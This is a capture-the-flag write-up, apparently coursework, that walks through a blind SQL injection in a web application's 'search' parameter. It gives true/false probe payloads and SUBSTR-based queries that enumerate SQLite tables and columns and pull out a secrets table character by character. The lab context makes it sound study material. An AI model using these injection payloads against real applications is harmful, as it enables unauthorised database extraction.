# Challenge `Sometimes we are just temporarily blind` writeup

- **Vulnerability:** What type of vulnerability is being exploited
  Blind SQL Injection (Inference-based SQL Injection)
- **Where:** Where is the vulnerability present
  `search` GET parameter of the web application
- **Impact:** What results of exploiting this vulnerability
  Allows extraction of the whole database even without direct output of the blogs
- NOTE: Any other observation
  The script takes long time to run but I put the output at the end of the file

## Steps to reproduce

1. Let's try if we can still inject code in the seach parameter
  When we try `' AND 1 = 1 --` we get:
  ```plaintext
  Found 4 articles with search query '' AND 1 = 1 --'
  ```
  When we try `' AND 1 = 0 --` we get:
  ```plaintext
  Found 0 articles with search query '' AND 1 = 0 --'
  ```
2. Observe different application responses (“Found X article(s)”) to distinguish TRUE vs FALSE.
  Even tough we can not see the output, we still know if the statement is true or false.
  This reminds of the exploits we used to do:
  ```python
  if (high):
    low = true
  else:
    low = false
  ```
3. Use blind inference to:
  The idea is to create a script where we ask if a certain statement about the the table is true. The more we ask, the more we know about the database
  So we keep searching `' AND ({condition}) --` and see if it finds something

  1. Confirm in fact there is 3 tables with the condition being being:
    ```sql
    (SELECT COUNT(*) FROM sqlite_master WHERE type='table') = 3
    ```

  2. Find the table names

    ```sql
    SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET i
    ```

    - `LIMIT 1 OFFSET i` selects one table name at a time.

    To extract the name, the script compares one character at a time:

    ```sql
    letter = 'A'
    SUBSTR((SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET i), pos, 1) = letter
    ```

    - `pos` is incremented until no more characters are found.
    - Each successful comparison appends a character to the reconstructed table name.

  3. Iterate through tables (note: the only table that actually matters is: super_s_sof_secrets)

    ```sql
    SELECT name FROM pragma_table_info('super_s_sof_secrets') LIMIT 1 OFFSET j
    ```

    - `pragma_table_info` returns metadata about a table’s columns.
    - As before, column names are extracted character-by-character using `SUBSTR`.

    1. Counting columns

      ```sql
      SELECT COUNT(*) FROM super_s_sof_secrets
      ```

      The script checks increasing values until the condition becomes TRUE

    2. Finding column names
      ```sql
      SELECT name FROM pragma_table_info('{table}') LIMIT 1 OFFSET {j}
      ```

      `LIMIT 1 OFFSET j` selects one column name at a time.

    3. counting rows 
      ```sql
      SELECT COUNT(*) FROM {table}
      ```

    4. Extracting the content of every row through each column
      ```sql
      column_name = 'secret'
      letter = A
      SUBSTR((SELECT column_name FROM super_s_sof_secrets LIMIT 1 OFFSET row), pos, 1) = letter
      ```

      Iterating through all letters, reveals the full contents of the table


5. Dump contents of the target table `super_s_sof_secrets` to recover the flag.

[(POC)](sometimes_we_are_just_temporarily_blind.py)
